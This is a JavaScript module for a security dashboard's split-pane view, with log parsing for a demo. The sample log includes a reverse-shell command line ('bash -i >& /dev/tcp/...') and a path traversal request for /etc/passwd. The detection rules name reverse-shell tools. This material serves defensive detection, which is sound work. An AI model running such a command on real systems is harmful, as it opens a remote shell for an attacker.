// Split view for Sentinel: a log viewer and an alert detail panel side by side (or stacked)
// with a draggable, keyboard operable divider. The pane class keeps all of its state in plain
// fields and only writes to the page when it has a container, so it runs in Node for the tests.

export const STORAGE_KEY = 'sentinel-split-layout';
export const LAYOUTS = ['side', 'stacked'];
export const SNAP_POINTS = [25, 50, 75];
export const PANES = ['primary', 'secondary'];

export const clamp = (value, low, high) => Math.min(high, Math.max(low, value));
const round2 = (value) => Math.round(value * 100) / 100;

// Percentage of the dock that sits before the pointer. Side by side only x matters, stacked only y.
export function pointerToRatio(point, rect, layout = 'side') {
  const side = layout === 'side';
  const length = side ? rect.width : rect.height;
  if (!(length > 0)) return 50;
  return ((side ? point.x - rect.left : point.y - rect.top) / length) * 100;
}

// Pulls the value onto the nearest snap point when it is within `reach` percent of one.
export function snapToNearest(value, points = SNAP_POINTS, reach = 3) {
  let nearest = null;
  for (const point of points) {
    const distance = Math.abs(point - value);
    if (distance <= reach && (nearest === null || distance < Math.abs(nearest - value))) nearest = point;
  }
  return nearest ?? value;
}

function browserStorage() {
  try {
    return globalThis.localStorage ?? null;
  } catch {
    return null;
  }
}

export class CybersecuritySentinelSplitPane {
  constructor(container = null, options = {}) {
    this.container = container;
    this.handle = null;
    this.min = options.min ?? 15;
    this.max = options.max ?? 85;
    this.step = options.step ?? 5;
    this.fineStep = options.fineStep ?? 1;
    this.snapPoints = options.snapPoints ?? SNAP_POINTS;
    this.snapReach = options.snapReach ?? 3;
    this.names = options.names ?? ['Primary pane', 'Secondary pane'];
    this.storage = options.storage === undefined ? browserStorage() : options.storage;
    this.storageKey = options.storageKey ?? STORAGE_KEY;
    this.onUpdate = options.onUpdate ?? null;
    this.ratio = clamp(Number(options.ratio) || 50, this.min, this.max);
    this.layout = LAYOUTS.includes(options.layout) ? options.layout : 'side';
    this.hidden = null;
    this.forcedStack = false;
    this.dragging = false;
  }

  // Narrow screens always stack, whatever layout was picked.
  get activeLayout() {
    return this.forcedStack ? 'stacked' : this.layout;
  }

  // Size of the primary pane as drawn: a hidden pane counts as 0 or 100.
  get visibleRatio() {
    if (this.hidden === 'primary') return 0;
    if (this.hidden === 'secondary') return 100;
    return this.ratio;
  }

  setRatio(percentage, { snap = false } = {}) {
    const value = Number(percentage);
    if (percentage === null || percentage === '' || !Number.isFinite(value)) return this.ratio;
    let next = clamp(value, this.min, this.max);
    if (snap) next = clamp(snapToNearest(next, this.snapPoints, this.snapReach), this.min, this.max);
    this.ratio = round2(next);
    this.hidden = null;
    this.render();
    return this.ratio;
  }

  toggleOrientation() {
    this.layout = this.layout === 'side' ? 'stacked' : 'side';
    this.render();
    return this.layout;
  }

  // Hides one pane; hiding the pane that is already hidden brings the split back.
  togglePane(which) {
    if (!PANES.includes(which)) return this.hidden;
    this.hidden = this.hidden === which ? null : which;
    this.render();
    return this.hidden;
  }

  setForcedStack(value) {
    this.forcedStack = Boolean(value);
    this.render();
  }

  reset() {
    this.ratio = 50;
    this.hidden = null;
    this.render();
    return this.ratio;
  }

  // Window splitter keys. Returns true when the key did something.
  handleKey(key, { shift = false } = {}) {
    const amount = shift ? this.fineStep : this.step;
    if (key === 'ArrowLeft' || key === 'ArrowUp') this.setRatio(this.visibleRatio - amount);
    else if (key === 'ArrowRight' || key === 'ArrowDown') this.setRatio(this.visibleRatio + amount);
    else if (key === 'Home') this.setRatio(this.min);
    else if (key === 'End') this.setRatio(this.max);
    else if (key === 'Enter') this.togglePane(this.hidden ?? 'primary');
    else return false;
    return true;
  }

  // Turns `handle` into the divider: pointer dragging (mouse, pen, touch), keys and double click reset.
  initDrag(handle) {
    this.handle = handle;
    handle.setAttribute('role', 'separator');
    handle.setAttribute('tabindex', '0');
    handle.setAttribute('aria-valuemin', '0');
    handle.setAttribute('aria-valuemax', '100');

    const stop = () => {
      if (!this.dragging) return;
      this.dragging = false;
      this.container?.classList.remove('dragging');
      this.saveLayoutState();
    };

    handle.addEventListener('pointerdown', (event) => {
      if (event.button !== 0 || !this.container) return;
      event.preventDefault();
      handle.setPointerCapture?.(event.pointerId);
      handle.focus?.();
      this.dragging = true;
      this.container.classList.add('dragging');
    });
    handle.addEventListener('pointermove', (event) => {
      if (!this.dragging) return;
      const ratio = pointerToRatio({ x: event.clientX, y: event.clientY }, this.container.getBoundingClientRect(), this.activeLayout);
      // Shift drags freely, otherwise the divider snaps to 25 / 50 / 75 when it gets close.
      this.setRatio(ratio, { snap: !event.shiftKey });
    });
    for (const type of ['pointerup', 'pointercancel', 'lostpointercapture']) handle.addEventListener(type, stop);
    handle.addEventListener('keydown', (event) => {
      if (event.altKey || event.ctrlKey || event.metaKey) return;
      if (!this.handleKey(event.key, { shift: event.shiftKey })) return;
      event.preventDefault();
      this.saveLayoutState();
    });
    handle.addEventListener('dblclick', () => {
      this.reset();
      this.saveLayoutState();
    });
    this.render();
    return this;
  }

  saveLayoutState() {
    if (!this.storage) return false;
    try {
      this.storage.setItem(this.storageKey, JSON.stringify({ ratio: this.ratio, layout: this.layout, hidden: this.hidden }));
      return true;
    } catch {
      return false;
    }
  }

  // Reads a saved layout back. Missing or broken values keep what is there now.
  restoreLayoutState() {
    if (!this.storage) return false;
    let saved;
    try {
      saved = JSON.parse(this.storage.getItem(this.storageKey));
    } catch {
      return false;
    }
    if (!saved || typeof saved !== 'object') return false;
    if (Number.isFinite(saved.ratio)) this.ratio = round2(clamp(saved.ratio, this.min, this.max));
    if (LAYOUTS.includes(saved.layout)) this.layout = saved.layout;
    this.hidden = PANES.includes(saved.hidden) ? saved.hidden : null;
    this.render();
    return true;
  }

  render() {
    const shown = this.visibleRatio;
    const layout = this.activeLayout;
    if (this.container) {
      this.container.style.setProperty('--primary', String(shown));
      this.container.dataset.layout = layout;
      this.container.dataset.hidden = this.hidden ?? 'none';
      for (const pane of this.container.querySelectorAll('[data-pane]')) pane.inert = pane.dataset.pane === this.hidden;
    }
    if (this.handle) {
      const value = Math.round(shown);
      this.handle.setAttribute('aria-valuenow', String(value));
      this.handle.setAttribute('aria-valuetext', `${this.names[0]} ${value}%, ${this.names[1]} ${100 - value}%`);
      // Panes side by side are split by an upright bar, so the separator is vertical.
      this.handle.setAttribute('aria-orientation', layout === 'side' ? 'vertical' : 'horizontal');
    }
    this.onUpdate?.(this);
  }
}

// ---------- Log parsing for the demo panes ----------

const IPV4 = '(?:\\d{1,3}\\.){3}\\d{1,3}';

// Ordered from most to least serious; the first rule that matches wins.
const RULES = [
  { test: /\/dev\/tcp\/|bash -i|\bnc\s+-e\b/i, severity: 'critical', category: 'Reverse shell attempt' },
  { test: /\.\.\//, severity: 'high', category: 'Path traversal probe' },
  { test: /failed password|invalid user|authentication failure/i, severity: 'medium', category: 'Failed login' },
  { test: /\bUFW BLOCK\b|\bDROP\b/, severity: 'low', category: 'Blocked connection' },
  { test: /COMMAND=/, severity: 'low', category: 'Privileged command' },
  { test: /accepted (password|publickey)/i, severity: 'info', category: 'Successful login' },
];

export const SEVERITIES = ['critical', 'high', 'medium', 'low', 'info'];

export function classifyMessage(message) {
  const rule = RULES.find((candidate) => candidate.test.test(message));
  return rule ? { severity: rule.severity, category: rule.category } : { severity: 'info', category: 'Other' };
}

// Splits "2026-11-30T22:14:01Z host proc[pid]: message" and pulls out the remote address and user.
export function parseLogLine(line) {
  const text = String(line).trim();
  const match = /^(\S+)\s+(\S+)\s+([^\s:[]+)(?:\[(\d+)\])?:\s*(.*)$/.exec(text);
  if (!match) return { raw: text, time: null, host: null, process: null, pid: null, message: text, ip: null, user: null, port: null, ...classifyMessage(text) };
  const [, time, host, process, pid, message] = match;
  const ip = new RegExp(`(?:SRC=|from |^|/dev/tcp/)(${IPV4})`).exec(message)?.[1] ?? null;
  const userMatch = /for (?:invalid user )?(\S+) from|Invalid user (\S+) from|^(\S+) : |^(\S+) ran:/.exec(message);
  const user = userMatch ? userMatch.slice(1).find(Boolean) : null;
  const port = /\bDPT=(\d+)/.exec(message)?.[1] ?? null;
  return { raw: text, time, host, process, pid: pid ?? null, message, ip, user, port: port && Number(port), ...classifyMessage(message) };
}

// Parses every line and adds context from the rest of the log: how often the same address shows
// up, and whether a login succeeded right after a run of failures (which bumps it to high).
export function analyzeLog(lines) {
  const entries = lines.map(parseLogLine);
  const failuresSoFar = new Map();
  return entries.map((entry, index) => {
    const sameIp = entry.ip ? entries.filter((other) => other.ip === entry.ip).length : 0;
    const failedBefore = entry.ip ? failuresSoFar.get(entry.ip) ?? 0 : 0;
    const result = { ...entry, index, sameIp, failedBefore, note: null };
    if (entry.category === 'Failed login' && entry.ip) {
      failuresSoFar.set(entry.ip, failedBefore + 1);
      result.note = `Failed login ${failedBefore + 1} from ${entry.ip} in this log.`;
    }
    if (entry.category === 'Successful login' && failedBefore >= 3) {
      result.severity = 'high';
      result.note = `This login worked after ${failedBefore} failed attempts from the same address. Check whether the account was brute forced.`;
    }
    return result;
  });
}

export const SAMPLE_LOG = [
  '2026-11-30T22:14:01Z bastion-01 sshd[2211]: Failed password for root from 203.0.113.42 port 52214 ssh2',
  '2026-11-30T22:14:03Z bastion-01 sshd[2211]: Failed password for root from 203.0.113.42 port 52218 ssh2',
  '2026-11-30T22:14:06Z bastion-01 sshd[2213]: Invalid user oracle from 203.0.113.42 port 52230',
  '2026-11-30T22:15:40Z bastion-01 sshd[2240]: Accepted publickey for deploy from 198.51.100.7 port 40112 ssh2',
  '2026-11-30T22:16:02Z bastion-01 sudo[2251]: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx',
  '2026-11-30T22:17:15Z edge-fw kernel: [UFW BLOCK] IN=eth0 OUT= SRC=192.0.2.88 DST=10.0.0.5 PROTO=TCP SPT=44321 DPT=3389',
  '2026-11-30T22:17:16Z edge-fw kernel: [UFW BLOCK] IN=eth0 OUT= SRC=192.0.2.88 DST=10.0.0.5 PROTO=TCP SPT=44322 DPT=445',
  '2026-11-30T22:19:48Z web-02 nginx[880]: 203.0.113.42 - - "GET /cgi-bin/../../etc/passwd HTTP/1.1" 400',
  '2026-11-30T22:21:12Z bastion-01 sshd[2290]: Accepted password for root from 203.0.113.42 port 52301 ssh2',
  '2026-11-30T22:21:30Z web-02 bash[3302]: www-data ran: bash -i >& /dev/tcp/203.0.113.42/4444 0>&1',
];

// ---------- Page wiring ----------

function setUpPage() {
  const $ = (id) => document.getElementById(id);
  const narrow = globalThis.matchMedia('(max-width: 700px)');
  const entries = analyzeLog(SAMPLE_LOG);
  let selected = entries.findIndex((entry) => entry.severity === 'critical');

  const say = (text) => {
    $('status').textContent = text;
  };

  const syncToolbar = (pane) => {
    const value = Math.round(pane.visibleRatio);
    $('readout').textContent = `${value} / ${100 - value}`;
    $('stack-switch').setAttribute('aria-checked', String(pane.activeLayout === 'stacked'));
    $('stack-switch').disabled = pane.forcedStack;
    $('narrow-note').hidden = !pane.forcedStack;
    $('hide-logs').setAttribute('aria-pressed', String(pane.hidden === 'primary'));
    $('hide-detail').setAttribute('aria-pressed', String(pane.hidden === 'secondary'));
  };

  const pane = new CybersecuritySentinelSplitPane($('dock'), { names: ['Log viewer', 'Alert detail'], onUpdate: syncToolbar });
  pane.restoreLayoutState();
  pane.setForcedStack(narrow.matches);
  pane.initDrag($('splitter'));
  narrow.addEventListener('change', () => pane.setForcedStack(narrow.matches));

  const showDetail = () => {
    const entry = entries[selected];
    $('detail-empty').hidden = Boolean(entry);
    $('detail-fields').hidden = !entry;
    if (!entry) return;
    const badge = $('detail-severity');
    badge.textContent = entry.severity;
    badge.dataset.severity = entry.severity;
    $('detail-category').textContent = entry.category;
    $('detail-time').textContent = entry.time ?? 'Unknown';
    $('detail-host').textContent = entry.process ? `${entry.host} (${entry.process}${entry.pid ? ` pid ${entry.pid}` : ''})` : entry.host ?? 'Unknown';
    $('detail-ip').textContent = entry.ip ? `${entry.ip}, ${entry.sameIp} ${entry.sameIp === 1 ? 'line' : 'lines'} in this log` : 'None found';
    $('detail-user').textContent = entry.user ?? 'None found';
    $('detail-port').textContent = entry.port ? String(entry.port) : 'Not in this line';
    $('detail-note').textContent = entry.note ?? '';
    $('detail-note').hidden = !entry.note;
    $('detail-raw').textContent = entry.raw;
  };

  const renderLines = () => {
    const needle = $('log-filter').value.trim().toLowerCase();
    const visible = entries.filter((entry) => !needle || entry.raw.toLowerCase().includes(needle) || entry.category.toLowerCase().includes(needle));
    $('log-count').textContent = `${visible.length} of ${entries.length} lines`;
    $('log-lines').replaceChildren(...visible.map((entry) => {
      const item = document.createElement('li');
      const button = document.createElement('button');
      button.type = 'button';
      button.className = 'log-line';
      button.dataset.index = String(entry.index);
      button.dataset.severity = entry.severity;
      button.setAttribute('aria-pressed', String(entry.index === selected));
      const level = document.createElement('span');
      level.className = 'level';
      level.textContent = entry.severity;
      const text = document.createElement('code');
      text.textContent = entry.raw;
      button.append(level, text);
      item.append(button);
      return item;
    }));
  };

  $('log-lines').addEventListener('click', (event) => {
    const button = event.target.closest('button[data-index]');
    if (!button) return;
    selected = Number(button.dataset.index);
    $('log-lines').querySelectorAll('button[data-index]').forEach((other) => other.setAttribute('aria-pressed', String(other === button)));
    showDetail();
    say(`Showing line ${selected + 1}: ${entries[selected].category}, ${entries[selected].severity}.`);
  });
  $('log-filter').addEventListener('input', renderLines);

  $('stack-switch').addEventListener('click', () => {
    pane.toggleOrientation();
    pane.saveLayoutState();
    say(pane.layout === 'stacked' ? 'Panes stacked.' : 'Panes side by side.');
  });
  $('reset-split').addEventListener('click', () => {
    pane.reset();
    pane.saveLayoutState();
    say('Split reset to 50 / 50.');
  });
  [['hide-logs', 'primary', 'Log viewer'], ['hide-detail', 'secondary', 'Alert detail']].forEach(([id, which, name]) => {
    $(id).addEventListener('click', () => {
      const hidden = pane.togglePane(which);
      pane.saveLayoutState();
      say(hidden === which ? `${name} hidden.` : `${name} shown.`);
    });
  });

  renderLines();
  showDetail();
}

if (typeof document !== 'undefined') setUpPage();
